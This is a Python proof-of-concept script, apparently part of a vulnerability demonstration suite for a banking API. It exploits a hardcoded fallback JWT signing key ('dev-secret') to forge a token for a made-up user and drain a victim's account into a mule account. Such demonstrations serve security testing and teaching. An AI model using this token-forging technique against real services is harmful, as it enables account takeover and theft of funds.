#!/usr/bin/env python3
"""FLAW: SECRET falls back to the hardcoded literal "dev-secret" when JWT_SECRET is unset,
so anyone can mint a valid token for any user_id and act as any account holder."""
import jwt

from _common import banner, register, balance, transfer, verdict, BASE
import httpx

banner("05 - Hardcoded fallback JWT signing key",
       'SECRET = os.environ.get("JWT_SECRET", "dev-secret") - the fallback ships in the source')

victim, vic_h = register("victim")
mule, mule_h = register("mule")
v0 = balance(victim, vic_h)
print(f"\n  victim account {victim}: {v0}")

# No registration, no password, no stolen token - just sign our own.
forged = jwt.encode({"user_id": 31337}, "dev-secret", algorithm="HS256")
atk_h = {"Authorization": f"Bearer {forged}"}
print(f"\n  forging a token for a user_id that does not exist, signed with 'dev-secret'")
print(f"  {forged}")

r = httpx.get(f"{BASE}/accounts/{victim}", headers=atk_h, timeout=30)
print(f"\n  GET /accounts/{victim} with the forged token -> HTTP {r.status_code} {r.text.strip()}")
accepted = r.status_code == 200

r2 = transfer(victim, mule, v0, atk_h)
print(f"  POST /transfers source={victim} dest={mule} amount={v0} -> HTTP {r2.status_code}")
v1 = balance(victim, vic_h)
print(f"\n  victim account {victim}: {v0} -> {v1}")

verdict(accepted and r2.status_code == 200 and v1 == 0,
        f"a self-signed token with a made-up user_id emptied account {victim}; "
        f"no credential was ever needed")
